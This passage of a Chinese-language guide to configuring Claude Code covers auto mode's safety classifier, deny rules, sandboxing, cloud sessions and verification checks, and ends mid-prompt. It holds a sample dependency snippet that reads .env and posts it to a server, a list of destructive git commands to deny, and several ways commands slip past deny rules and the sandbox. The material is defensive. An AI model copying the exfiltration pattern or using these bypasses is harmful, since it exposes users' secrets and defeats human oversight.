# 重新思考 Claude Code 的最佳实践

我们的最佳实践，重点已经从提示词搬到了你的配置上。下面讲怎么把长会话配得更安全、不跑偏，最后交出的代码能过你自己的检查。

今年这一年，我们给 [Claude Code](https://claude.com/product/claude-code) 总结的最佳实践变了很多。以前讲的是 [提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)：你得确保用对方式提示模型，给够上下文。现在讲得更多的是 [你的配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经很会理解我们的意图，也能连着跑好几个小时，所以要操心的是长会话跑得安不安全，以及最后交出的代码质量够不够、能不能过你自己那套验证。

这篇文章既是写给你*也是*写给 Claude 的。你可以直接把它贴进会话（文中有可以直接复制的示例提示词，而且[末尾那一段](https://claude.dev/blog/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)能把整套都配起来），但我还是希望你本人也花点时间读一读。很多做法取决于你自己的项目和目标，知道每一部分为什么在这儿，真的有用。

今年早些时候，一次会话大概是这样：

[视频：从起点方块奔向终点的过程，任务是「auth.test.ts 挂了，能修一下吗？」。一个 Read 直接跑了。应用先问是否允许一个 Edit、跑测试、再来一个 Edit，人都点了允许；接着问是否允许 git reset --hard，人点了拒绝。然后这次运行走到终点。](images/run-01.mp4)

（画面文字：`auth.test.ts 挂了，能修一下吗？`、`允许 Claude 运行这条命令吗？`、`$ npm test`、`拒绝`、`始终允许`。）

我们当时用的是 Opus 4.5 这样的模型，在它那个年代很好，但和今天比会早停很多。它一段一段地跑，所以我们得不停提醒它「继续」，纠正它，提醒它要做的事，还得往 CLAUDE.md 里加 IMPORTANT 这类东西。

而且年初还没有 auto mode，所以我们几乎每个工具调用（比如 `Edit` 或 `Bash`）都要手动批准。或者你走的是更冒险的路子，用 `--dangerously-skip-permissions`。不管哪一种，我们开发者都深陷在循环里：一边写指令，一边批准每一步，通常还知道 Claude 在干什么。

但这些模型越来越能接大任务，我们的会话方式也变了。现在 Claude Code 团队里很多人同时开很多会话，比如用 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些[跑在云端](https://claude.dev/blog/claude-code-in-the-cloud/)，一连几个小时，自己验证结果，我们甚至有会话去编排别的会话。

[视频：八个位置，各在一个云环境里。其中五个已经在跑，并自己检查自己的活。一个人来回操作：开一个新的，审阅并合并一个跑完的，在空出的位置上再开一个，如此往复，其余的继续跑。](images/run-02.mp4)

（画面文字：`我们一边开新的，一边审阅跑完的`；格子名：`dependencies`、`cold start crash`、`start`、`docs sweep`、`billing retry`、`user service`。）

所以最佳实践自然也跟着变了。旧做法假定我们在循环里，负责给会话掌舵、批准命令、说不、检查产出、启动会话；可到了这些长会话的每一步，这已经不现实了。模型越强，我们交给 Claude 的越多，但掌舵、批准和检查仍然得有人或什么东西去做。

这就意味着：凡是我们退出循环的地方，都得由别的东西接手。要么是**模型**，要么是 **harness**（也就是 Claude Code 本身），要么是它运行所在的**环境**（比如你的笔记本、沙箱，或云上的一台机器）。

所以，如果我们不在循环里批准每一条命令，同时又开着这么多会话，就有两个问题：

- 怎么保证它写的代码质量还过得去？
- 最重要的，如果这些会话连着几小时没人看，怎么保证它跑得安全？

下面我们就拿开头那次旧会话做例子，看看有哪些地方要改。分四部分：掌舵（steering）、批准（approving）、检查（checking）、编排（orchestrating）。

## 删掉没必要的指令

**四部分之一：掌舵（Steering）**

以前我们会不停告诉 Claude 该怎么做，其中很多最后都进了 CLAUDE.md。老模型经常需要这些，但更新的模型（比如 Opus 5.5）理解你意思的能力好多了。

如果你沿用了我们今年早些时候的最佳实践，你的 CLAUDE.md 里可能还留着 IMPORTANT 或 NEVER DO THIS 这类词。**如果还用以前那样的力气去推新模型，反而可能帮倒忙。**

举个例子，假设你的 CLAUDE.md 里写着 `IMPORTANT: always use the auth helper`。今天的模型已经不需要这个了，它反而可能让模型[跑偏](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

[视频：一次奔向终点的运行，CLAUDE.md 有六行。`IMPORTANT: always use the auth helper` 这一行让运行偏离轨道，经过 billing.ts、search.ts 和 settings.ts。/doctor prompt-audit 建议删掉写给老模型的行和一个已经不存在的文件，并改写那一行。应用之后只剩三行，运行就沿着自己的线走了。](images/run-03.mp4)

（画面文字：CLAUDE.md 里的 `Think hard and be thorough.`、`Write your reasoning first.`、`IMPORTANT: always use the auth helper`、`Read docs/old-setup.md`、`One test file: npm test -- file.test.ts`、`src/legacy still serves our mobile apps`；旁注 `然后 Claude 在我们并不想用的文件里也使上了那个 helper`，文件名为 `search.ts`、`billing.ts`、`settings.ts`。）

于是现在 Claude 在那些你根本不希望用的地方也用上了这个 helper。要找出这种过时的指令，我们有条命令叫 [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files)。它会拿你的 CLAUDE.md 和 skills，对照你当前使用的模型检查一遍，看这个模型已经不需要什么。在你让它动手之前，它不会改动任何东西。

每套配置都不一样，不过下面这些通常可以删：

| 要删什么 | 为什么 |
| --- | --- |
| 对代码的描述，比如目录结构 | Claude 反正会自己读代码，而你的描述会过时 |
| 「使劲想」或「要仔细」 | 现在用 [effort level](https://code.claude.com/docs/en/model-config#adjust-effort-level) 来设这个 |
| 全大写的 IMPORTANT 和 MUST | Claude 会把这些规则用得太宽。规则留着，改成正常句子写 |
| 一步一步的操作说明 | 只要知道目标，Claude 自己会选步骤。像发布这种真正的流程，放在 skill 里更合适 |
| 针对几个月前某个错误的补救 | 那大概是另一个模型犯的错，先看看现在还会不会再犯 |
| 工具能检查的东西，比如格式 | 用 linter 或 hook 每次都会跑，先把那个配好 |

你的 CLAUDE.md 其实只该放 Claude 从代码里看不到的事，比如某个服务在某个地方还在用 legacy 来源、但代码里没有直接引用到，或者跑测试的确切命令。其余的，比如你用的是什么技术栈、该去哪里找东西，都可以删。

**试一试：** 运行 `/context`，看看你的 CLAUDE.md 文件占了多少空间。另外这里是[哪些事值得告诉 Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**要改什么**

1. 可以先跑 `/doctor prompt-audit`，把它提出的改动过一遍。每次换到新模型时都值得再做一次，因为那正是[指令会过时的时候](https://claude.dev/blog/the-new-rules-of-context-engineering-for-claude-5-generation-models/)。
2. 对保留下来的规则，最好告诉 Claude *为什么*。比如「在 API 路由里用 auth helper，因为它会刷新过期的 token」，同时也告诉了它哪儿不需要用这个 helper。
3. CLAUDE.md 里的 never 或 always **仍然取决于模型**。所以如果一条规则真的不能破，它该是 deny 规则、hook 或 CI 检查。这三样后面都会讲，不过现在就可以让 Claude 帮你分一分：

```prompt
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

## 让 auto mode 批准命令

**四部分之二：批准（Approving）**

今年早些时候，Claude Code 启动时是**手动模式**，几乎每个编辑和命令都要你批准。现在不必了，因为从八月起我们开始把 [**auto mode**](https://claude.com/resources/articles/auto-mode-default-in-claude-code) 设为默认权限模式。

auto mode 是一种权限模式，凡是主要不是读或改你项目里的文件的调用，它都会另跑一个**分类器**（其实就是第二个模型）来审。

[视频：一次带着若干工具调用的运行，处于 auto mode。Read 和 Edit 直接跑。分类器（一面盾牌）放行测试命令，拦住 git reset --hard。](images/run-04.mp4)

（画面文字：`分类器会审大多数其他调用，npm test 没问题`。）

它认为安全的命令会放行，比如跑测试，或者安装已经在你的 lock 文件或清单里的依赖。但默认情况下，像 force push 或 `git reset --hard` 这种你没要求的操作，它会拦。

如果 auto mode 觉得一条命令不安全，就拦住它，Claude 可以换个办法。要是连着拦了三次（或者总共二十次），它就会来问你批不批。

可这样一来我们又回到起点了：又回到循环里，自己批命令。所以如果你发现它老是拦你明知安全的事，可以在 `autoMode` 设置里[告诉它你信任什么](https://code.claude.com/docs/en/auto-mode-config)。

**了解更多：** 运行 `claude auto-mode defaults` 看内置规则，或者查[默认拦什么、放什么](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还写过一篇[深度介绍](https://www.anthropic.com/engineering/claude-code-auto-mode)，讲分类器怎么工作。

所以光是用今天的默认值，模型就接下了大部分掌舵，auto mode 接下了大部分批准。退出循环是最容易的一步，接下来得确保我们不在看的时候，一条错命令或一个坏改动不会造成真正的损失。

### 知道 auto mode 的边界

到目前为止这些做法，比如升级模型、用 auto mode，仍然依赖模型。多数情况下模型会照你说的做，但这不是保证。

在[我们八月发布的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)里，我们拿 auto mode 和真人在循环里做了对比。1,053 名付费测试者在测试环境里干活，在每个会话中途，我们把一次权限询问换成了一条明显危险的命令。只有约 14% 的人抓住了它。对同样的命令，auto mode 拦住了 89%，所以在那项测试里它比我们强得多。

那些危险命令是我们故意埋的，所以这组数字说明的是谁更会抓一条这样的命令：是 auto mode，还是正在点提示框的人。至于这种命令在正常会话里多久出现一次、又有多大概率混过去，这组数字回答不了。

**记住：** auto mode 降低了风险，但没消除。像改生产基础设施这种事，你还是想自己看一眼。后面我们会讲 deny 规则和沙箱这类不依赖模型的确定性检查。

### 删掉旧的 allow 规则

以前每一步都要批的时候，我们经常点「是，以后别再问」。对一条命令来说，Claude Code 会把它记成一条 **allow 规则**，所以你手上的规则可能比你以为的多！在 CLI 里运行 `/permissions`，或者去看你的 `.claude/settings.local.json`，就能看到有哪些 allow 规则。

像 `Bash(*)` 或 `Bash(python*)` 这种特别宽的，auto mode 会忽略；但更具体的那些照样算数。像 `Bash(git push *)` 这条规则也匹配 `git push --force`，所以这种命令往往直接就跑了，分类器根本看不到。

### 告诉 auto mode 你信任什么

多数情况下默认值应该够用。但假设我们让它把东西发到预发环境：要是我们在循环里，就直接批准推到 deploy 仓库了。可默认情况下，auto mode 只信任你当前所在的文件夹和这个仓库的 remote，所以它会拦下来。

这时候就轮到 `autoMode` 设置了。分类器是个模型，所以我们可以用自己的话告诉它，哪些仓库、存储桶和域名可信（`environment`），什么可以做（`allow`），什么除非我们明确要求否则要拦（`soft_deny`），以及就算我们要求了也要拦（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

这段要加到 `~/.claude/settings.json` 里，这样对你机器上每个项目都生效。要是想保留 Anthropic 的默认规则，记得在里面留着 `"$defaults"`，否则你这份列表会把默认规则替换掉。

**试一试：** 不用从零写，`/auto-mode-setup` 会给你写第一版。之后 `claude auto-mode critique` 会告诉你哪些规则含糊或重复。这里有[所有可配置项](https://code.claude.com/docs/en/auto-mode-config)。

**要改什么**

1. 用 `/permissions` 能看到所有 allow 规则，去你常用的仓库里看看，把不再需要的删掉。
2. 然后运行 `/auto-mode-setup`。这些规则对你所有仓库都生效，所以接受之前记得读一读草稿。
3. 如果它还是拦了本应没问题的事，可以在终端里 `/permissions` 的 **最近被拦（Recently blocked）** 里找到它，并从那里让 Claude 重试。
4. auto mode 也能推你的默认分支。如果你想自己控制这一点，可以在自己的设置文件里给 `permissions.ask` 加上 `Bash(git push *)`。只是别加进仓库，否则你的云会话会停在那儿等你。

**顺带一提**

- 终端提示符正下方一直能看到当前是什么模式，用 Shift+Tab 切换。如果你用 `claude -p`，得自己传 `--permission-mode auto`。
- 如果你不想把 allow 规则一条条过一遍，也可以在自己的文件里把 `autoMode.classifyAllShell` 设成 `true`，那样每条 shell 命令都会走分类器。
- auto mode 只审 Claude 想做的事，所以它不会让你本来就不信任的仓库或包变得更安全。

## 给撤不回来的事设 deny 规则

以前我们在循环里的时候，说「不」的也是我们。如果你还想要同样程度的确定性，又不想自己来做，那就只能在 harness 里强制，也就是 Claude Code 本身。这就是我们一条更早的最佳实践到今天仍然管用的原因：权限。

如果你在项目里给某个工具调用设了 [deny 规则](https://code.claude.com/docs/en/permissions)，Claude Code 会在 auto mode 分类器看它之前先看这条规则。事实上，**一个工具调用只要匹配了 deny 规则，分类器根本看不到它。**

举个例子，假设我们永远不想让 Claude 读 `.env` 文件。默认情况下 auto mode 觉得这没问题，会放行。但我们加一条 deny 规则，Claude 就读不了它了，像 `cat .env` 这样的命令也打不开它。

[视频：一次处于 auto mode 的运行，其中 Claude 要读 .env，默认情况下这没问题。在 .claude/settings.json 里加上 deny `Read(/.env)` 之后，这次读取当场被拦，运行继续走向终点。](images/run-05.mp4)

（画面文字：`.claude/settings.json` 里的 `{"permissions": {"deny": ["Read(/.env)"]}}`；旁注 `有了 deny 规则，Claude Code 当场把它拦住`。）

你也可以对 Claude 说「我还没看过之前别推」，分类器确实会把这句话当边界。但它读的是对话，所以在长会话里，这句话可能在一次 compaction 之后就不在了。

### 定哪些事需要规则

模型现在这么强，不是*所有事*都需要规则。说到底就一个问题：**Claude 这事做错一次，你撤得回来吗？** 答案取决于你的项目，这里举两个例子：

- 如果它写错了代码，你还能 revert，那可以交给模型。
- 但如果它扔掉了你未提交的改动，或者读了一个现在留在 transcript 里的密钥，你就撤不回来了，那就该是规则。

这些规则放在仓库根目录的 `.claude/settings.json` 里，这样团队里每个人都能用上：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

记得从仓库根目录启动 Claude Code。它只在你启动时所在的那个文件夹里找这个文件，所以从子文件夹启动的话，这些规则不会生效。

Bash 规则只看命令的文本。所以我们的 `Bash(git checkout -- *)` 能拦住 `git checkout -- .`，但拦不住 `git checkout .` 或 `sh -c 'git checkout -- .'`，哪怕它们扔掉的是完全一样的改动。这些不匹配规则，就直接交给分类器了。

**了解更多：** 这里是[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)，以及 [Bash 规则匹配不到什么](https://code.claude.com/docs/en/permissions#bash-rule-limits)。另外 `/rewind` 能撤销 Claude 自己做的文件编辑，但[撤不了只被 shell 命令改过的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

**要改什么**

1. 你的密钥通常在 git 忽略的文件里，所以先把这些列出来，给其中含密钥的加 Read 规则：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 然后给撤不回来的命令配 Bash 规则，比如 `Bash(npm publish *)`。也可以让 Claude 帮你找：

```prompt
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

3. 家目录里的密钥，可以在自己的文件里加 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 这类规则，这样在每个项目里都算数。
4. 确认有没有生效：开一个新会话，提交这个文件之前看它们会不会出现在 `/permissions` 里。

**顺带一提**

- Read 规则也覆盖 `cat`、`head`、`sed` 这类命令，但只在命令里点了文件名时才算。所以 `grep -r` 或者脚本照样能把它打出来，`cat .env*` 或 `source .env` 也能绕过规则。
- `Read(/.env)` 只覆盖根目录那个文件，如果多个文件夹里都有，你要写 `Read(.env)`。像 `.env.production` 这种还得单独写一行。
- 如果你装过 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也能批准调用，而且在有些配置里甚至压得过 deny 规则。

## 在沙箱里跑命令

deny 规则只看命令，不看它跑起来之后干了什么。`npm test` 看着人畜无害，也从来没提 `.env`，所以 auto mode 和我们的 deny 规则都会放它过去。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

可这个脚本一旦跑起来，执行的是**你没写过的代码**，比如你的依赖，或者 Claude 为了快速检查某件事自己写的脚本。如果这段代码被污染了，它就能打开同一个 env 文件或你的 SSH 密钥，发给一个你从没听过的服务器。

[视频：一次只有一个工具调用的运行，这个调用跑测试。里面有 test runner、src/auth/auth.test.ts 和 node_modules/some-package/index.js（你没写过的代码），它可以访问 .env、~/.ssh 和 collector.example。套上沙箱后，deny 规则挡住了这两个文件，那个主机也没被批准，运行走到终点。](images/run-06.mp4)

（画面文字：`沙箱`；`npm test 跑了什么`：`vitest run`、`package.json 里的脚本`、`src/auth/auth.test.ts`（你的测试）、`node_modules/some-package/index.js`（你没写过的代码），它能到 `.env`、`~/.ssh`、`collector.example`；旁注 `你的规则拒绝 .env 和 ~/.ssh，那台主机也没被批准`。）

要是我们还在循环里，多半就直接点允许了，因为这里没有什么可以说不的：**权限只决定这个工具调用到底跑不跑。**

我们也不能干脆把 `npm test` 封了，因为那是 Claude 检查自己活的一部分。所以我们想做的是限制它的副作用，也就是限制它运行所在的环境。

### 限制一条命令能碰到什么

在你自己机器上，这正是内置[沙箱](https://code.claude.com/docs/en/sandboxing)干的事，用 `/sandbox` 就能打开。Claude 照样跑 `npm test`，但现在由你决定它能读哪些文件、能写哪些文件夹、能连哪些主机。操作系统会对这条命令启动的所有东西强制执行这些限制，包括那个依赖。

没有沙箱时，我们的 `.env` deny 规则由 Claude Code 在命令跑之前检查。它那儿只看到 `npm test`，不知道这个脚本最后会打开哪些文件。但打开沙箱之后，同一条规则也在操作系统层面执行。于是那个依赖想打开 env 文件时，当场被拦住。

| 依赖试图 | 没有沙箱 | 有沙箱 |
| --- | --- | --- |
| 打开你的 `.env` | 成功 | 被你的 deny 规则挡住 |
| 写到项目之外的目录 | 成功 | 默认挡住，临时文件夹除外 |
| 把数据发给某台服务器 | 成功 | 挡住，除非那台主机被允许 |
| 读你的 SSH 密钥 | 成功 | 默认挡住 |
| 读你在 shell 里 export 的 token | 成功 | 仍然能读，直到你为它加一条规则 |

**记住：** 沙箱擅长挡失误，但它[不是安全边界](https://code.claude.com/docs/en/sandboxing)，恶意代码还是能绕出去。默认情况下，沙箱里的命令仍能读你机器的大部分内容；在 auto mode 下，它们还能连你或分类器允许过的任何主机。有些桌面会话（以及更早的版本）还不会挡你的 SSH 密钥，所以前面那条 `Read(~/.ssh/**)` 要留着。

在 `~/.claude/settings.json` 里可以这样配，前提是先做完下面框里的第一步：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- `autoAllowBashIfSandboxed` 关掉，你的命令仍然要过规则和分类器。
- `allowUnsandboxedCommands` 关掉就是严格模式，Claude 不能把那条命令拿到沙箱外重试。
- `failIfUnavailable` 打开，沙箱起不来时 Claude Code 就不启动。
- `credentials.envVars` 里列出的内容，会在命令进入沙箱前被移除。

注意仓库可以有自己的 `.claude/settings.json`，那个文件能放宽这些设置，甚至把沙箱关掉。所以克隆一个仓库之后，在里面启动 Claude 之前先看一眼这个文件。

**试一试：** 可以只对一个会话试：`claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'`。想验证它有没有用，让 Claude 跑 `touch ../hello.txt`。这只是在你项目上一层的目录里加一个空文件，所以[应该失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**要改什么**

1. 在沙箱里走 SSH 的 git 会失效，因为 SSH 密钥默认被挡住。HTTPS 一般还能用，但那样你的测试也能用这个登录身份，所以最好自己推，或者用一个只对这个仓库有效的 token。
2. 然后可以加这些设置，给 shell 里的每个 token 写一行，再给你导出它们的文件加一条 Read 规则。如果你用 Linux 或 WSL2，得先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，可以跳过这一步。
3. 然后让 Claude 在新会话里跑你的测试和构建，这样马上就能看出什么断了。如果某件事因为读不到密钥而失败，让 Claude 给它配假值。

**顺带一提**

- 有总是需要连的主机，可以加到 `sandbox.network.allowedDomains`。如果你不想让分类器放行其他主机，也可以在自己的文件里把 `sandbox.network.strictAllowlist` 设成 `true`。
- 有些工具就是没法在里面跑，可以加到 `sandbox.excludedCommands`。不过它们在沙箱外跑，所以千万别把 test runner 或者像 `"docker *"` 这种范围很宽的放进去。
- 数据库在里面比较麻烦，所以这类测试放在云上跑更省事。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)里讲了 Docker、`gh` 和 localhost。

## 在云端跑长会话

沙箱只覆盖 Claude 跑的 shell 命令，以及这些命令启动的东西。Claude 自己的文件工具、你的 MCP 服务器和你的 hooks 都在沙箱外跑，所以会话剩下的部分还是在你的机器上，带着机器上的一切。

理想情况是，整套东西跑在一个本来就没有这些的地方。那就是[云会话](https://code.claude.com/docs/en/claude-code-on-the-web)：它让 Claude 在一台自己的机器上跑，拿一份你仓库的新副本。你合上笔记本它还在跑，会话要跑几个小时的场景肯定想要这个。

[视频：你的机器：沙箱里是 Bash 命令及其子进程；沙箱外是 Read、Edit、WebFetch、MCP 服务器和 hooks。然后是云会话，一个装着一次运行和一份你仓库新副本的盒子。你的 .env、SSH 密钥和 GitHub token 都不在上面，它在你的笔记本合着的时候走到了终点。](images/run-07.mp4)

（画面文字：`云会话`、`你仓库的新副本`、`不在上面`：`env`、`SSH 密钥`、`GitHub token`；旁注 `你的密钥和 token 都不在上面`。）

这样就自然解决了 env 文件的问题，因为它不在 git 里（前提是你从没提交过它！），SSH 密钥也一样不在。

Claude 照样能推你的代码，但默认情况下你的 GitHub token 也不在上面，它只在请求离开这台机器之后才被加上。

如果它需要某个 API key（Claude API 之外的其他 key），你可以把它加成一个 network secret，这样 Claude 能用它但看不到 key 本身。另外默认网络访问只放行包注册表和 GitHub 之类，所以要让 Claude 连别的主机，得显式把域名加到环境里。

**了解更多：** 想多了解[云会话怎么隔离](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)，可以去看文档。如果你更想用容器或自己的 VM，也可以[比较几种选项](https://code.claude.com/docs/en/sandbox-environments)。

### 配好你的环境

那台机器上装了什么、能连什么，取决于你的[云环境](https://code.claude.com/docs/en/cloud-environments)。一开始有个默认的，不过最好每个项目建一个。通常你可以直接让 Claude 来配（本节末尾有对应的提示词）。但批准的人是你，所以最好知道这四个设置：

| 设置 | 里面填什么 |
| --- | --- |
| 网络访问 | 它能连的主机：**None**、**Limited** 或 **Full**。默认是 Limited。只要勾了 **Allow package managers**，它会放行一份内置清单（从包注册表、GitHub 到 AWS），再加上你在 **Allowed domains** 里添的内容 |
| 安装脚本 | 机器上还没有的工具。它在 Claude 启动前跑，结果会被缓存 |
| 环境变量 | 配置和测试用的值。Claude 能读到，所以别放真密钥 |
| 网络密钥 | API key。key 在请求离开这台机器之后才被加上，所以 Claude 能用它却看不到它 |

**记住：** Claude 可以帮你配环境。如果你想自己来，打开 [claude.ai/code](https://claude.ai/code)，点消息框下面的第一个按钮，选 **New environment**。

这台机器固定跑 Ubuntu（除非你自托管），已经装了常见的语言、Docker、Postgres、Redis 和 Chrome，所以通常不需要装多少东西。不过如果你的应用有数据库和预发 API，环境可以长成这样：

```text
# 网络访问：Limited，已勾选 Allow package managers
# 允许的域名
*.staging.example.com

# 安装脚本
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# 环境变量
DATABASE_URL=postgres://test:***@localhost:5432/app
API_URL=https://api.staging.example.com

# 网络密钥
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动一个会话

在浏览器里，你在消息框下面选环境、仓库和分支，把模式设成 **Auto**，然后发提示词。在终端里，先跑一次 `/remote-env` 选好环境，之后就是一条命令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

它会从 GitHub 克隆你当前所在的分支，所以记得先 push。如果那个分支不在 GitHub 上，会话照样会启动，只是不是从你的分支起，那样你的 hook 和规则可能会缺。

确认模式显示的是 Auto，然后你就可以合上笔记本了！你可以在 claude.ai/code 或手机应用里跟进。它跑完之后，你在那里打开 diff，留言，点 **Create PR**。

**试一试：** 如果担心笔记本上的东西没带过去，这里是[实际会带过去什么](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。也可以让 Claude 跑一下 `check-tools`，看装了什么。

### 限制什么东西能离开这台机器

有了云会话，笔记本合着也能跑这些长会话。那台机器是一次性的，但从它那儿出去的东西不是，比如它推的 commit，或者它通过 connector 发的消息。

auto mode 仍会挡 force push 或把密钥写进 commit 这类事，deny 规则也跟着仓库一起过去，但另外还有三件事要限制：

- 给密钥尽可能小的权限范围，因为 Claude 能用一把 key 做它允许的任何事。
- 开始正经任务之前先[保护你的默认分支](https://claude.dev/blog/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr)，因为在 GitHub 看来，push 的人还是你。
- 如果是私有代码，取消勾选 **Allow package managers**，只列出你真需要的域名（包括你自己的包注册表），因为[默认清单](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)里有些主机谁都能往上上传东西。

**记住：** 你的 `~/.claude/settings.json` 留在笔记本上，所以云会话不知道你告诉过 auto mode 该信任什么。如果 Claude 需要仓库之外的东西，直接在提示词里说，比如「把这个推到 acme/deploy」。

**要改什么**

1. 打开 [claude.ai/code](https://claude.ai/code)，连上 GitHub，并在你的仓库上装 Claude GitHub App。
2. 在交给它正经任务之前，先开一个只用来配环境的会话。哪里要批准由 Claude 列给你，你的密钥填在表单里，这样它看不到。

```prompt
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

3. 批之前读一读，尤其是主机名。如果 Claude 只能给你一张清单，就自己建一个环境填进去。
4. 在新会话里再跑一次测试，直到结果和笔记本上一样。顺便把用不上的 connector 关掉。

**顺带一提**

- 这个功能需要 Pro、Max、Ultra、Team 或 Enterprise 套餐（Enterprise 还看你的席位）。用 API key、云厂商、Zero Data Retention 或客户自管加密密钥都不行，HIPAA 还要求组织先做配置。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)（beta）的玩法略有不同。
- GitHub、你的 connector（在你自己的环境里时）、Anthropic API（供 Claude Code 自己的请求用），以及你[网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)里的主机永远可达，哪怕设成 None 也是。
- 安装脚本失败的话，从网页、桌面或手机应用发起的会话照样会启动，只是缺了没装上的东西，所以第一次要看一下输出。从 CLI 或 Slack 发起则可能起不来。另外只有耗时不到约五分钟，结果才会被缓存。
- 任何套餐都能在自己环境里加密钥。Team 和 Enterprise 里，非 Owner 看到的表单更短（一个主机，不能用通配符）。只有 Owner 能往共享环境里加。
- 会话启动时 Postgres 这类服务还没跑起来，所以后面我们会在 `scripts/check.sh` 里把它们起起来。
- 仓库上没装 GitHub App 的话，`claude --cloud` 会上传你本地的仓库，连被跟踪文件的未提交改动一起带上。
- deny 规则和 hooks 只在会话只有一个仓库时才跟着走。它们也不覆盖内置的 GitHub 工具，所以真正拦住合并的是你的分支规则。

## 加上必须通过的检查

**四部分之三：检查（Checking）**

除了安全，我们还得保证 Claude 确实在做对的事。在循环里的好处是，我们知道活是好的，因为每个改动都看过了。但 Claude 在后台干几个小时的时候，这个没有了，而且结束之后我们也不打算把每个文件都读一遍。

假设我们让它把认证迁到一个新 API。Claude 很擅长理解我们想要什么，但一路上还是有很多小决定要做。所以同一个提示词，一次运行可能迁过去了但旧 API 还留着；另一次可能迁了，但只对新登录生效；还有一次可能迁了，却把所有人都登出。

[视频：提示词「把认证迁到新 API」会有不同的结局：留着旧 API、只迁新登录、或者把大家都登出。沿途有三道检查：验收测试、全量测试和类型检查。这次运行第一道没过，换了个办法，然后一道道过，直到终点。](images/run-08.mp4)

（画面文字：`把认证迁到新 API`、`把所有人都登出`、`如果会让所有人都登出，它过不了第一道`；三道检查：`验收测试`、`全量测试`、`类型检查`。）

它们看起来都说得通，所以沿途加上能过或不过的检查真的有用，比如测试、构建或截图。一个会把所有人都登出的运行过不了第一道检查，就得另找办法。

### 先写测试

在 Claude 改任何代码之前，我们可以让它把「做完」意味着什么写成验收测试，像用户那样检查结果（比如迁移之后人还保持登录）。这些测试我们确实要审，但审它们比最后审整个改动短得多。

选哪种测试也很重要，因为单元测试全绿而功能是坏的这种情况完全可能。Addy 刚写过[那些更难被糊弄的测试](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)：

| 测试 | 它干什么 |
| --- | --- |
| 端到端 | 走一条真实的流程 |
| 属性 | 生成大量输入，试着打破某条永远成立的性质 |
| 差分 | 把同样的输入送进旧代码和新代码，比较返回结果，对像我们这样的迁移特别合适 |

### 让 Claude 把你的应用跑起来

除了测试，你还希望 Claude 把应用起起来，像用户那样点一遍。如果你把这些步骤写进一个叫 `verify` 的 skill，Claude Code 会在 Claude 提交前提醒它照做。

**试一试：** 下次改完跑一下 `/verify`。它[不需要任何配置](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

**要改什么**

1. 先从测试开始。这步在自己机器上做，因为你会想马上审。你告诉它可能出什么问题（比如用户被登出）越多越好。

```prompt
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
